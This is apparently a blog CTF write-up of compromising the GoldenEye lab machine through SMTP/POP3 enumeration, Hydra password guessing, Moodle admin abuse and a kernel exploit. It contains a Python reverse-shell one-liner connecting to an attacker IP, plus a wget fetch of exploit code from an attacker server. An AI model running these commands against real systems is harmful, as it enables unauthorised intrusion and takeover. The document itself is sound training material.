---
title: "CTF: GoldenEye"
date: 2026-12-26
draft: false
github_link: ""
author: "nosebleeeddd"
tags:
  - CTF
  - Writeup
  - GoldenEye
  - Enumeration
  - Privilege Escalation
image: /images/goldeneye_ctf.png
description: "A penetration testing walkthrough of the GoldenEye machine, covering SMTP enumeration, POP3 credential discovery, Moodle exploitation, reverse shell access, and Linux privilege escalation."
toc: true
---

# GoldenEye — CTF Writeup

## Overview

This writeup documents the enumeration and exploitation process used to compromise the **GoldenEye** machine.

The objective was to identify exposed services, discover credentials through web and email enumeration, gain access to the Moodle application, obtain a reverse shell, and escalate privileges to root.

The machine demonstrates several penetration-testing concepts, including SMTP and POP3 enumeration, password cracking, HTML entity decoding, metadata analysis, reverse shell configuration, and Linux kernel privilege escalation.

**Target:** GoldenEye  
**Target IP:** 192.168.155.149  
**Attacker Machine:** Kali Linux

---

## 1. Reconnaissance

### Host Discovery

The first step was identifying the target machine on the local lab network.

The target was identified at:

```text
192.168.155.149
```

### Port Scanning

An Nmap scan was performed to identify exposed ports and enumerate running services.

```bash
nmap -sC -sV -p- 192.168.155.149
```

**Scan Results:**

| Port | Service | Version |
|---|---|---|
| 25/tcp | SMTP | GoldenEye SMTP |
| 80/tcp | HTTP | Apache 2.4.7 (Ubuntu) |
| 55006/tcp | POP3S | Dovecot |
| 55007/tcp | POP3 | Dovecot |

Port 25 exposed an SMTP service identifying itself as:

```text
220 ubuntu GoldentEye SMTP Electronic-Mail agent
```

Port 80 hosted the GoldenEye Primary Admin Server webpage.

The machine also exposed two POP3 services: an SSL-enabled service on port 55006 and a non-SSL service on port 55007.

---

## 2. Service Enumeration

### SMTP Enumeration — Port 25

Netcat was used to connect directly to the SMTP service and retrieve its banner.

```bash
nc -vn 192.168.155.149 25
```

**Service Banner:**

```text
220 ubuntu GoldentEye SMTP Electronic-Mail agent
```

This confirmed that the target was running an SMTP service.

### HTTP Enumeration — Port 80

Navigating to the web server on port 80 revealed the GoldenEye Primary Admin Server landing page.

The index page referenced a login page located at:

```text
/sev-home/
```

### Source Code Enumeration

Inspecting the page source revealed a reference to `terminal.js`.

Interacting with the terminal exposed hidden information instructing the user to change their password.

The password was encoded using HTML Character Entity Encoding.

**Discovered Credentials:**

```text
Username: boris
Password: &#73;&#110;&#118;&#105;&#110;&#99;&#105;&#98;&#108;&#101;&#72;&#97;&#99;&#107;&#51;&#114;
```

Decoding the HTML entities gives us:

```text
InvincibleHack3r
```

### Directory Discovery

Gobuster was used to enumerate additional directories and files on the web server.

```bash
gobuster dir -u http://192.168.155.149:80 \
-w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
-x .txt,.bak,.html,.php
```

**Results:**

```text
index.html       (Status: 200)
server-status    (Status: 403)
```

### Nikto Scan

Nikto was also used to identify potentially interesting files and web server misconfigurations.

```bash
nikto -h http://192.168.155.149
```

<!--![Nikto scan results](/images/goldeneye_ctf.png)-->

### Additional Web Enumeration

Further enumeration revealed:

```text
/splashAdmin.php
```

Navigating to this page provided a hint that the target did not have GCC installed. Instead, it suggested using `cc` when compiling programs.

This information would become useful later during privilege escalation.

### POP3 Enumeration — Ports 55006 and 55007

The target exposed POP3 on port `55007`, rather than the default port 110.

The service on port `55006` was also identified as SSL-enabled POP3.

We focused on the non-SSL POP3 service on port 55007 for credential enumeration.

---

## 3. Initial Access — Credential Discovery

### GoldenEye Login

The credentials discovered in the webpage source can be used to access the login page at `/sev-home/`.

```text
Username: boris
Password: InvincibleHack3r
```

After logging in, inspecting the bottom of the page source revealed additional usernames.

**Discovered Users:**

```text
Natalya
Boris
```

### POP3 Password Cracking

With the usernames identified, Hydra was used to attempt password discovery against the POP3 service.

```bash
hydra -L found-users.txt \
-P /usr/share/wordlists/fasttrack.txt \
192.168.155.149 -s 55007 pop3
```

### Connecting to POP3 with Netcat

Netcat can be used to connect to the POP3 service and manually enumerate available messages.

```bash
nc 192.168.155.149 55007
```

Useful POP3 commands:

```text
LIST          - List available messages
RETR <index>  - Retrieve a message
```

Inspecting message 2 revealed another set of credentials and an internal domain that needed to be configured locally.

**Discovered Credentials:**

```text
Username: xenia
Password: RPC90rulez!
Domain: servernaya-station.com/gnocertdir
```

### Configuring /etc/hosts

To access the internal domain, we need to add the target's IP address and hostname to our local `/etc/hosts` file.

```bash
sudo nano /etc/hosts
```

Add the following entry:

```text
192.168.155.149    servernaya-station.com
```

We can now navigate to:

```text
http://servernaya-station.com/gnocertdir
```

The directory reveals a Moodle CMS installation.

---

## 4. Moodle Enumeration

### Initial Login

Using the credentials recovered from the POP3 message, we can authenticate to the Moodle application.

```text
Username: xenia
Password: RPC90rulez!
```

Once logged in, we can enumerate user profiles and messages to identify additional accounts.

During this process, we discover another username associated with Dr. Doak.

```text
Username: doak
```

### Cracking Dr. Doak's Password

Hydra was used again to attempt password discovery against the POP3 service.

```bash
hydra -l doak \
-P /usr/share/wordlists/fasttrack.txt \
192.168.155.149 -s 55007 pop3
```

**Discovered Password:**

```text
goat
```

### Enumerating Dr. Doak's Messages

Connect to the POP3 service again using Netcat.

```bash
nc 192.168.155.149 55007
```

List the available messages and retrieve the interesting ones.

```text
LIST
RETR <index>
```

A message revealed another set of credentials.

```text
Username: dr_doak
Password: 4England!
```

We can use these credentials to log in to Moodle.

### Discovering the Secret Folder

After logging in as `dr_doak`, we enumerate the profile and discover a secret folder belonging to James.

Inside the folder is a file named `s3cret.txt`.

Download the file and inspect its contents.

```bash
cat s3cret.txt
```

The contents point us toward another file on the web server:

```text
/dir007key/for-007.jpg
```

<!--![James's secret folder and file discovery](/images/goldeneye-secret-folder.png)-->

---

## 5. Steganography and Credential Discovery

### Downloading the Image

We download the image identified in `s3cret.txt` for further analysis.

```bash
wget http://servernaya-station.com/dir007key/for-007.jpg
```

### Steganography Analysis

First, we attempt to identify hidden data using Steghide.

```bash
steghide --info for-007.jpg
```

We can also attempt a StegSeek scan:

```bash
stegseek for-007.jpg
```

No useful information was recovered from this attempt.

### Extracting EXIF Metadata

Next, we inspect the image metadata using ExifTool.

```bash
exiftool for-007.jpg
```

The image description contains Base64-encoded information.

We can decode the value using:

```bash
echo '<base64>' | base64 -d
```

The decoded information provides the administrator password referenced in the message to 007.

**Discovered Credentials:**

```text
Username: admin
Password: xWinter1995x!
```

---

## 6. Initial Access — Gaining a Reverse Shell

### Moodle Administrator Access

Using the recovered administrator credentials, we can log in to the Moodle administration interface.

```text
Username: admin
Password: xWinter1995x!
```

We can modify the path to the Aspell executable.

Aspell is a spell-checking utility that is executed when the editor's word checker is used.

Navigate to:

```text
Server > System paths > Path to aspell
```

Replace the existing path with the following Python reverse shell command:

```bash
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<KALI-IP>",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

**Note:** Replace `<KALI-IP>` with your Kali machine's IP address so the target connects back to your listener.

### Changing the Spell Engine

Next, navigate to the TinyMCE HTML editor settings and change the spell engine to `PSpellShell`.

```text
Plugins > Text editors > TinyMCE HTML editor > Spell engine > PSpellShell
```

### Setting Up the Listener

On the attacking machine, start a Netcat listener on port 4444.

```bash
nc -nvlp 4444
```

Navigate to:

```text
My profile > Blogs > Add a new entry
```

Click the word checker to trigger the configured command.

<!--![Moodle word checker triggering the reverse shell](/images/goldeneye-reverse-shell.png)-->

If successful, the target should connect back to the Netcat listener, providing a shell.

---

## 7. Post-Exploitation Enumeration

### System Enumeration

With access to the target, we begin enumerating the operating system and available system information.

```bash
ls -la
uname -a
```

The kernel information identifies the system as running Ubuntu with kernel version 3.13.

This provides a starting point for researching potential local privilege escalation vulnerabilities.

---

## 8. Privilege Escalation

### Searching for Kernel Exploits

We can search Exploit-DB for potential privilege escalation vulnerabilities affecting the identified kernel.

```bash
searchsploit Linux Ubuntu 3.13.0
```

<!--![SearchSploit results for Ubuntu kernel 3.13](/images/goldeneye-searchsploit.png)-->

One potential exploit was identified:

```text
37292.c
```

### Identifying Available Compilers

Earlier enumeration revealed that GCC is not installed on the target.

We can check which compilers are available:

```bash
which gcc
which cc
```

Since `cc` is available, we need to modify the exploit to use it instead of GCC.

### Modifying the Exploit

Open the exploit source:

```bash
vim 37292.c
```

Locate the compiler call:

```c
lib = system("gcc
```

Change it to use `cc` instead:

```c
lib = system("cc
```

### Transferring the Exploit

We can transfer the modified exploit from Kali to the target using a temporary Python HTTP server.

On the attacking machine, navigate to the directory containing `37292.c` and start the server.

```bash
python3 -m http.server 8000
```

On the target machine, navigate to `/tmp` and download the exploit.

```bash
cd /tmp
wget http://<KALI-IP>:8000/37292.c
```

### Compiling and Executing the Exploit

Compile the exploit using the available `cc` compiler.

```bash
cc -o exploit 37292.c
```

Give the compiled binary executable permissions and run it.

```bash
chmod 777 exploit
./exploit
```

<!--![Privilege escalation exploit execution](/images/goldeneye-exploit.png)-->

If the exploit succeeds, we should obtain elevated privileges.

---

## 9. Capturing the Flag

After successfully escalating privileges, navigate to the root directory and read the flag file.

```bash
cd /root
cat .flag.txt
```

<!--![GoldenEye root flag](/images/goldeneye-flag.png)-->

---

## Attack Path Summary

The compromise followed this sequence:

1. **Reconnaissance:** Identified the GoldenEye target at `192.168.155.149`.
2. **Port Scanning:** Discovered SMTP, HTTP, POP3S, and POP3 services.
3. **Web Enumeration:** Inspected the landing page source and discovered Boris's credentials.
4. **POP3 Enumeration:** Used Hydra and Netcat to discover credentials and retrieve email messages.
5. **Domain Configuration:** Added `servernaya-station.com` to `/etc/hosts` and discovered the Moodle application.
6. **Moodle Enumeration:** Discovered additional user accounts and credentials through profiles and messages.
7. **Steganography and Metadata Analysis:** Investigated `for-007.jpg` and decoded Base64 information from its metadata.
8. **Administrator Access:** Used the recovered credentials to access Moodle administration.
9. **Initial Access:** Modified the Aspell path and spell engine to trigger a reverse shell.
10. **Post-Exploitation:** Enumerated the target operating system and kernel version.
11. **Privilege Escalation:** Modified and executed the identified kernel exploit using the available `cc` compiler.
12. **Flag Capture:** Accessed `/root/.flag.txt`.

---

## Lessons Learned

This machine demonstrates several important penetration-testing concepts:

- **SMTP Enumeration:** Service banners can reveal information about exposed mail services.
- **Web Enumeration:** Inspecting page source and JavaScript files can expose hidden information and credentials.
- **HTML Entity Encoding:** Encoded strings can conceal readable credentials without providing meaningful encryption.
- **POP3 Enumeration:** Email services can expose messages containing credentials, usernames, and internal infrastructure details.
- **Password Cracking:** Hydra can be used to test discovered usernames against an authorized password list.
- **Virtual Host Configuration:** Editing `/etc/hosts` allows access to applications configured for internal hostnames.
- **Moodle Enumeration:** User profiles, messages, and application settings can reveal additional attack paths.
- **Metadata Analysis:** ExifTool can reveal information embedded in image metadata, including encoded strings.
- **Reverse Shells:** Misconfigured application settings can create opportunities for command execution.
- **Linux Privilege Escalation:** Kernel vulnerabilities can provide a path to elevated privileges.
- **Compiler Enumeration:** Identifying available development tools is important when compiling exploits on restricted systems.

**Conclusion:** GoldenEye demonstrates how multiple services and seemingly unrelated pieces of information can be combined during a penetration test. Through SMTP and POP3 enumeration, credential discovery, Moodle investigation, metadata analysis, and local privilege escalation, we were able to progress from initial reconnaissance to root access.
